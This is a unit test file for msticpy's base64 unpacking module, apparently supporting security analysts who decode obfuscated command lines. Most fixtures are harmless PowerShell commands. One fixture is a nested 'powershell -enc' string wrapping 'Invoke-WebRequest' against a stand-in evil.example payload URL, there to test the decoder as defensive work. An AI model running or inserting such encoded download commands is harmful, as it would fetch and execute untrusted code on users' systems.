# -------------------------------------------------------------------------
# Copyright (c) Microsoft Corporation. All rights reserved.
# Licensed under the MIT License. See License.txt in the project root for
# license information.
# --------------------------------------------------------------------------
"""Base64unpack test class."""
import base64
import codecs
import gzip
import io
import zipfile
import unittest
from os import path

import pandas as pd
import pytest

from msticpy.transform import base64unpack as b64

from ..unit_test_lib import TEST_DATA_PATH


class TestB64Unpack(unittest.TestCase):
    """Unit test class."""

    def test_archive_string(self):
        try:
            input_txt = None
            FILE_NAME = path.join(TEST_DATA_PATH, "b64text_inzip.txt")
            with open(FILE_NAME, "r") as f_handle:
                input_txt = f_handle.read()

            self.assertIsNotNone(input_txt)

            result_str, result_df = b64.unpack_items(input_string=input_txt, trace=True)
            print(result_str)
            # assert result_df.shape == (2, 12)
            self.assertIsNotNone(result_str)
            self.assertIsNotNone(result_df)

            result_str, result_df = b64.unpack(input_string=input_txt, trace=True)
            print(result_str)
            # assert result_df.shape == (2, 12)
            self.assertIsNotNone(result_str)
            self.assertIsNotNone(result_df)

        except FileNotFoundError as ex:
            self.fail(msg="Exception {}".format(str(ex)))

    def test_nested_archive(self):
        try:
            input_txt = None
            FILE_NAME = path.join(TEST_DATA_PATH, "base64msg.txt")
            with open(FILE_NAME, "r") as f_handle:
                input_txt = f_handle.read()

            self.assertIsNotNone(input_txt)

            result_str, result_df = b64.unpack_items(input_string=input_txt, trace=True)
            self.assertEqual(result_df.shape, (8, 12))
            self.assertIsNotNone(result_str)
            self.assertIsNotNone(result_df)

            result_str, result_df = b64.unpack(input_string=input_txt, trace=True)
            self.assertEqual(result_df.shape, (8, 12))
            self.assertIsNotNone(result_str)
            self.assertIsNotNone(result_df)

            result_str, result_df = b64.unpack(input_string=input_txt, trace=True)
            self.assertEqual(result_df.shape, (8, 12))
            self.assertIsNotNone(result_str)
            self.assertIsNotNone(result_df)

        except FileNotFoundError as ex:
            self.fail(msg="Exception {}".format(str(ex)))

    def test_nested_archive_df(self):
        try:
            input_txt = None
            FILE_NAME = path.join(TEST_DATA_PATH, "base64msg.txt")
            with open(FILE_NAME, "r") as f_handle:
                input_txt = f_handle.read()

            self.assertIsNotNone(input_txt)
            # create datframe for input with 2 rows and add same data to both
            input_df = pd.DataFrame(data=["a", "b"], columns=["input"], index=[0, 1])
            input_df["input"] = input_txt
            result_df = b64.unpack_items(data=input_df, column="input", trace=True)
            # we should get 2x the rows as the previous test (since data is duplicated)
            # plus 2 added columns
            self.assertEqual(result_df.shape, (16, 15))
            self.assertIsNotNone(result_df)

            result_df = b64.unpack_df(data=input_df, column="input", trace=True)
            # we should get 2x the rows as the previous test (since data is duplicated)
            # plus 2 added columns
            self.assertEqual(result_df.shape, (16, 15))
            self.assertIsNotNone(result_df)

        except FileNotFoundError as ex:
            self.fail(msg="Exception {}".format(str(ex)))


_TWO_PAD_COMMAND = "powershell -command Get-Process | Out-File procs.txt"
_ONE_PAD_COMMAND = "powershell -command Get-Service | Out-File svc.txt"
_LINE_END_COMMAND = "powershell -command Get-ChildItem C:/Temp | Out-File temp.txt"
_UNPADDED_COMMANDS = [_TWO_PAD_COMMAND, _ONE_PAD_COMMAND]


def _unpadded(text):
    encoded = base64.b64encode(text.encode()).decode()
    assert encoded.endswith("=")
    return encoded.rstrip("=")


@pytest.mark.parametrize("text", _UNPADDED_COMMANDS)
def test_unpack_decodes_unpadded_string(text):
    _, result_df = b64.unpack(input_string=_unpadded(text))
    assert result_df["decoded_string"].tolist() == [text]


@pytest.mark.parametrize("text", _UNPADDED_COMMANDS)
def test_unpack_decodes_unpadded_string_inside_command(text):
    command = f"cmd /c echo {_unpadded(text)} | more"
    result_str, result_df = b64.unpack(input_string=command)
    assert result_df["decoded_string"].tolist() == [text]
    assert result_str.startswith("cmd /c echo <decoded")
    assert result_str.endswith("</decoded> | more")


def test_unpack_decodes_unpadded_string_with_line_break():
    encoded = _unpadded(_TWO_PAD_COMMAND)
    _, result_df = b64.unpack(input_string=f"{encoded[:40]}\r\n{encoded[40:]}")
    assert result_df["decoded_string"].tolist() == [_TWO_PAD_COMMAND]


@pytest.mark.parametrize("prefix", ["", "x ", "xy ", "xyz "])
def test_unpack_items_decodes_unpadded_string_at_line_end(prefix):
    line = f"{prefix}{_unpadded(_LINE_END_COMMAND)}"
    _, result_df = b64.unpack_items(input_string=line)
    assert result_df["decoded_string"].tolist() == [_LINE_END_COMMAND]


@pytest.mark.parametrize("prefix", ["a ", "ab ", "cmd /c "])
def test_unpack_items_decodes_padded_string_at_line_end(prefix):
    encoded = base64.b64encode(_LINE_END_COMMAND.encode()).decode()
    _, result_df = b64.unpack_items(input_string=f"{prefix}{encoded}")
    assert result_df["decoded_string"].tolist() == [_LINE_END_COMMAND]


def test_unpack_df_decodes_unpadded_values():
    input_df = pd.DataFrame({"cmd": [_unpadded(text) for text in _UNPADDED_COMMANDS]})
    result_df = b64.unpack_df(data=input_df, column="cmd")
    assert result_df["decoded_string"].tolist() == _UNPADDED_COMMANDS
    assert result_df["src_index"].tolist() == [0, 1]


@pytest.mark.parametrize(
    "text",
    [
        "reg query HKLM/SOFTWARE/Microsoft/Windows/CurrentVersion/Run/updater",
        "az vm show --ids /subscriptions/0b6f3a2e-1c4d-4e5f-9a8b-7c6d5e4f3a2b/"
        "resourceGroups/myResourceGroupName/providers/Microsoft.Compute/"
        "virtualMachines/myVM",
    ],
)
def test_unpack_leaves_unpadded_unknown_binary_alone(text):
    result_str, result_df = b64.unpack(input_string=text)
    assert result_str == text
    assert result_df.empty


def _gzip_payload():
    return gzip.compress(_TWO_PAD_COMMAND.encode() * 4, mtime=0)


def _zip_payload():
    buffer = io.BytesIO()
    with zipfile.ZipFile(buffer, "w", zipfile.ZIP_DEFLATED) as archive:
        info = zipfile.ZipInfo("cmd.txt", date_time=(2020, 1, 1, 0, 0, 0))
        archive.writestr(info, _TWO_PAD_COMMAND * 4, zipfile.ZIP_DEFLATED)
    return buffer.getvalue()


@pytest.mark.parametrize("payload", [_gzip_payload(), _zip_payload()], ids=["gz", "zip"])
def test_unpack_skips_truncated_unpadded_archive(payload):
    encoded = base64.b64encode(payload).decode()
    truncated = next(
        encoded[:end].rstrip("=")
        for end in range(len(encoded) - 8, 40, -1)
        if len(encoded[:end].rstrip("=")) % 4 in (2, 3)
    )
    result_str, result_df = b64.unpack(input_string=f"echo {truncated} | more")
    assert result_str == f"echo {truncated} | more"
    assert result_df.empty


@pytest.mark.parametrize(
    "value, expected",
    [
        ("QUJD", "QUJD"),
        ("QUI", "QUI="),
        ("QQ", "QQ=="),
        ("QUI=", "QUI="),
        ("QQ==", "QQ=="),
        ("QQ=", "QQ=="),
        ("QUJDR", "QUJDR"),
        ("QU\r\nI", "QU\r\nI="),
    ],
)
def test_b64_string_pad(value, expected):
    assert b64._b64_string_pad(value) == expected


@pytest.mark.parametrize(
    "text",
    [
        "powershell -command Get-Process | Out-File procs.txt",
        "powershell -command Get-Service | Out-File svcs.txt",
    ],
)
def test_unpack_utf16_retry_decodes_unpadded_token(text):
    raw = codecs.BOM_UTF16_LE + text.encode("utf-16-le")
    encoded = base64.b64encode(raw).decode()
    assert encoded.endswith("=")
    token = encoded.rstrip("=")

    result_str, _ = b64.unpack(input_string=token)
    assert result_str == token

    _, result_df = b64.unpack(input_string=token, utf16=True)
    assert result_df["decoded_string"].tolist() == [text]


if __name__ == "__main__":
    unittest.main()
    print("bye")


@pytest.mark.parametrize("missing", [None, float("nan"), pd.NA])
def test_unpack_df_skips_missing_values(missing):
    encoded = base64.b64encode(_TWO_PAD_COMMAND.encode()).decode()
    input_df = pd.DataFrame({"cmd": [missing, encoded, "dir"]}, dtype="object")
    result_df = b64.unpack_df(data=input_df, column="cmd")
    assert result_df["decoded_string"].tolist() == [_TWO_PAD_COMMAND]
    assert result_df["src_index"].tolist() == [1]


@pytest.mark.parametrize("column", ["Command Line", "_cmd", "class"])
def test_unpack_df_accepts_any_column_name(column):
    encoded = base64.b64encode(_TWO_PAD_COMMAND.encode()).decode()
    input_df = pd.DataFrame({column: [encoded, "dir"]})
    result_df = b64.unpack_df(data=input_df, column=column)
    assert result_df["decoded_string"].tolist() == [_TWO_PAD_COMMAND]
    assert result_df[column].tolist() == [encoded]


_NESTED_COMMAND = "Invoke-WebRequest http://evil.example/payload.exe"
_UNDECODABLE_TOKEN = "NotBase64ButLongEnoughToMatchTheSearchPattern"


@pytest.mark.parametrize("position", ["before", "after"])
def test_unpack_decodes_nested_string_next_to_undecodable_one(position, monkeypatch):
    # the decoder remembers strings that it could not decode: start with none
    monkeypatch.setattr(b64, "_UNDECODABLE_STRINGS", set())
    inner = base64.b64encode(_NESTED_COMMAND.encode()).decode()
    outer = base64.b64encode(f"powershell -enc {inner}".encode()).decode()
    tokens = [outer, _UNDECODABLE_TOKEN]
    if position == "before":
        tokens.reverse()

    first_str, first_df = b64.unpack(input_string=f"cmd {' '.join(tokens)}")
    second_str, second_df = b64.unpack(input_string=f"cmd {' '.join(tokens)}")

    assert _NESTED_COMMAND in first_str
    assert _UNDECODABLE_TOKEN in first_str
    assert _NESTED_COMMAND in first_df["decoded_string"].tolist()
    assert second_str == first_str
    assert second_df["decoded_string"].tolist() == first_df["decoded_string"].tolist()


@pytest.mark.parametrize("archive", [_gzip_payload(), _zip_payload()], ids=["gz", "zip"])
def test_unpack_reports_truncated_archive_as_binary(archive):
    """Test a cut off archive doesn't stop the other strings being decoded."""
    # Whole groups of three bytes, so that the base64 has no missing padding
    truncated = archive[: len(archive) // 2 // 3 * 3]
    encoded = base64.b64encode(truncated).decode()
    other = base64.b64encode(b"a readable string of text").decode()

    _, items = b64.unpack_items(input_string=f"cmd {encoded} -e {other}")
    decoded = dict(zip(items["original_string"], items["input_bytes"]))
    assert decoded == {encoded: truncated, other: b"a readable string of text"}

    data = pd.DataFrame({"cmd": [f"cmd {encoded}", f"cmd {other}"]})
    result = b64.unpack_df(data=data, column="cmd")
    assert list(result["src_index"]) == [0, 1]
